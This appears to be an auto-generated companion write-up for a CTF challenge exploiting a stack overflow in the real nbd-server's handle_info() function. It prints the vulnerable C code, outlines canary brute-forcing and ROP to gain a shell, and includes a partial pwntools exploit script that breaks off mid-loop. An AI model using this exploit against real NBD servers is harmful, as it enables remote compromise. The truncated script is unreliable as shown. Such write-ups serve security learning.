# Who Moved My Block

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2ABF622149D02A74`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/realworld-ctf-2022/who-moved-my-block/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/realworld-ctf-2022/who-moved-my-block/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2022
**Difficulty:** 

## Description

On Linux, network block device (NBD) is a network protocol that can be used to forward a block device (typically a hard disk or partition) from one machine to a second machine. As an example, a local machine can access a hard disk drive that is attached to another computer. https://github.com/NetworkBlockDevice/nbd

## Concept

On Linux, network block device (NBD) is a network protocol that can be used to forward a block device (typically a hard disk or partition) from one machine to a second machine. As an example, a local machine can access a hard disk drive that is attached to another computer. https://github.com/NetworkBlockDevice/nbd

## Objective

Reproduce the documented solution for Who Moved My Block and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Tools

python, pwntools

## Phases

### analysis: Write-up

Zero-day challenge in Linux network block device. There is a buffer overflow in handle_info() function. Both len and namelen can be controlled by an attacker, so socket_read() lead to a stack overflow. Thanks to the daemonized fork server, we can brute-force the stack canary and get a shell with ROP.

```c
static bool handle_info(CLIENT* client, uint32_t opt, GArray* servers, uint32_t cflags) {
	uint32_t namelen, len;
	char *name;
	int i;
	SERVER *server = NULL;
	uint16_t n_requests;
	uint16_t request;
	char buf[1024];
	bool sent_export = false;
	uint32_t reptype = NBD_REP_ERR_UNKNOWN;
	char *msg = "Export unknown";

	socket_read(client, &len, sizeof(len));
	len = htonl(len);
	socket_read(client, &namelen, sizeof(namelen));
	namelen = htonl(namelen);
	if(namelen > (len - 6)) {
		send_reply(client, opt, NBD_REP_ERR_INVALID, -1, "An OPT_INFO request cannot be smaller than the length of the name + 6");
		socket_read(client, buf, len - sizeof(namelen));
	}

    // ...
```

**Expected:** # Exploit written by jinmo123
from pwn import *
import multiprocessing

context.log_level = "error"
context.arch = "amd64"

def trial(args):
    (payload, oracle) = args
    con = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    con = remote("{target_ip}", 49191)

    con.send(
        flat(
            p32(1, endian="big") + b"IHAVEOPT",
            # NBD_OPT_INFO to trigger handle_info
            p32(6, endian="big"),
            p32(len(payload) + 4, endian="big"),  # len
            p32(0x2000, endian="big"),  # namelen
            payload,
            b"x" * 0x2000,
            p16(0),
        )
    )
    if oracle is None:
        return con
    con.send(
        b"IHAVEOPT" + p32(5, endian="big") + p32(0, endian="big") * 2,
    )
    try:
        con.shutdown(socket.SHUT_WR)
    except:
        pass
    payload = b""
    while True:
        try:
            chunk = con.recv(1024)
        except:
            break
        if not chunk:
            break
        payload

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/realworld-ctf-2022/who-moved-my-block/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/realworld-ctf-2022/who-moved-my-block/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
